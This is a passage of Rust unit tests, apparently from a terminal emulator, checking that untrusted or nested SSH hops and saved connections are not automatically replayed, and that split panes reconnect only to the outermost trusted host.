        c.framed_pid = Some(10);
        c
    }

    /// iTerm2 asks "Connect to Nested Host Again?" for a hop it2ssh here did not bind;
    /// Termurion never replays it (stricter).
    #[test]
    fn nested_hop_is_never_replayed() {
        use crate::ssh_secret::Claim;
        let args = |c: Conductor| c.reconnect_hops().map(|h| h.into_iter().map(|r| r.sshargs).collect::<Vec<_>>());
        for claim in [Claim::Invalid, Claim::Claimed] {
            let root = claimed("me@a.lan", Claim::ClaimedWithBoundArguments, None);
            let nested = claimed("me@b.lan", claim, Some(Box::new(root)));
            assert_eq!(args(nested), Some(vec!["me@a.lan".to_string()]));
        }
        // Control: a bound hop is replayed, as iTerm2.
        let root = claimed("me@a.lan", Claim::ClaimedWithBoundArguments, None);
        let nested = claimed("me@b.lan", Claim::ClaimedWithBoundArguments, Some(Box::new(root)));
        assert_eq!(args(nested).map(|h| h.len()), Some(2));
    }

    /// The claim is in no saved state, so a saved connection is never replayed; iTerm2 asks
    /// "Connect to This Host Again?" (stricter).
    #[test]
    fn connection_saved_without_an_origin_is_never_replayed() {
        let live = claimed("me@a.lan", crate::ssh_secret::Claim::ClaimedWithBoundArguments, None);
        assert!(live.reconnect_hops().is_some() && live.split_identity().is_some(), "control");
        let saved = Conductor::from_json(&live.json()).expect("restored");
        assert!(saved.reconnect_hops().is_none() && saved.split_identity().is_none());
        // Pending jumps saved with no mark (1.1.22) replay the first hop only (00c48fba5).
        let jumps = [reconnection("me@a.lan", None), reconnection("me@b.lan", None), reconnection("me@c.lan", None)];
        let marked = crate::ssh_jumps::jumps_value(&jumps);
        assert_eq!(crate::ssh_jumps::jumps_from(&marked).len(), 3, "control");
        let mut old = marked.clone();
        for item in old.as_array_mut().unwrap() {
            item.as_table_mut().unwrap().remove("argumentsTrusted");
        }
        assert_eq!(crate::ssh_jumps::jumps_from(&old), jumps[..1]);
        // Nothing after the first untrusted one, marked or not.
        let mut mixed = marked;
        mixed.as_array_mut().unwrap()[1].as_table_mut().unwrap().remove("argumentsTrusted");
        assert_eq!(crate::ssh_jumps::jumps_from(&mixed), jumps[..1]);
    }

    /// iTerm2 254b69486: Split Pane goes to the outermost host only, never a nested one.
    #[test]
    fn split_pane_reconnects_to_the_outermost_host_only() {
        use crate::ssh_secret::Claim;
        let root = claimed("me@a.lan", Claim::ClaimedWithBoundArguments, None);
        assert_eq!(root.split_identity().map(|i| i.hostname), Some("a.lan".to_string()), "control");
        for claim in [Claim::Invalid, Claim::Claimed, Claim::ClaimedWithBoundArguments] {
            let root = claimed("me@a.lan", Claim::ClaimedWithBoundArguments, None);
            let nested = claimed("evil.example", claim, Some(Box::new(root)));
            assert_eq!(nested.split_identity().map(|i| i.hostname), Some("a.lan".to_string()));
        }
        let root = claimed("me@a.lan", Claim::Claimed, None);
        assert_eq!(claimed("me@b.lan", Claim::ClaimedWithBoundArguments, Some(Box::new(root))).split_identity(), None, "an unbound root");
    }
}
